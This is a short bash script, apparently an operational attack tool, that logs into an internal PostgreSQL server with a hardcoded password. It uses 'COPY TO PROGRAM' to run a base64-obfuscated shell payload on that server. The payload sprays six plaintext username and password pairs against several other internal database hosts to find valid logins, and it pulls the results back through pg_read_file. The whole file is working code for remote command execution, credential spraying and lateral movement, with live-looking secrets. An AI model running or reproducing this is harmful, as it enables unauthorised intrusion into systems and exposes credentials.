#!/bin/bash
export PGPASSWORD=mip5Nm8P7UVCpEmh
cat > /tmp/q_cs6.sql <<'SQLEND'
copy (select '') to program 'echo IyEvYmluL2Jhc2gKZXhwb3J0IFBHQ09OTkVDVF9USU1FT1VUPTQKZm9yIGlwIGluIDEwLjE0Ni4xMjguNSAxMC4xNDYuMTI4LjE4IDEwLjE0Ni4xMjguMjEgMTAuMTQ2LjEyOC4yMiAxMC4xNDYuMTI4LjI1IDEwLjE0Ni4xMjguNDI7IGRvCiAgZm9yIHBhaXIgaW4gImxhZ286bWlwNU5tOFA3VVZDcEVtaCIgImlucHIzbWl1bTo0anRFWjFMdEgycnMiICJvYXV0aDo0anRFWjFMdEgycnMiICJjb3JlOnFTUmhFV0xjNTN6aCIgInByb2ZpbGVhcGk6MTA3WnFvbzlseVZLIiAibWFya2V0cGxhY2VhcGk6MTA3WnFvbzlseVZLIjsgZG8KICAgIHU9JHtwYWlyJSU6Kn07IHB3PSR7cGFpciMjKjp9CiAgICBvdXQ9JChQR1BBU1NXT1JEPSRwdyB0aW1lb3V0IDYgcHNxbCAtaCAkaXAgLVUgIiR1IiAtZCBwb3N0Z3JlcyAtQXRjICJzZWxlY3QgJ0FVVEhfT0sgJ3x8Y3VycmVudF91c2VyOyIgMj4mMSB8IGhlYWQgLTEpCiAgICBlY2hvICIkaXAgJHUgPT4gJG91dCIKICBkb25lCmRvbmUK | base64 -d > /tmp/e_cs6.sh; bash /tmp/e_cs6.sh > /tmp/o_cs6.txt 2>&1; base64 -w0 /tmp/o_cs6.txt > /tmp/o_cs6.b64';
select pg_read_file('/tmp/o_cs6.b64');
SQLEND
timeout 140 psql -h 10.17.0.75 -p 5432 -U lago -d lago -At -f /tmp/q_cs6.sql 2>&1
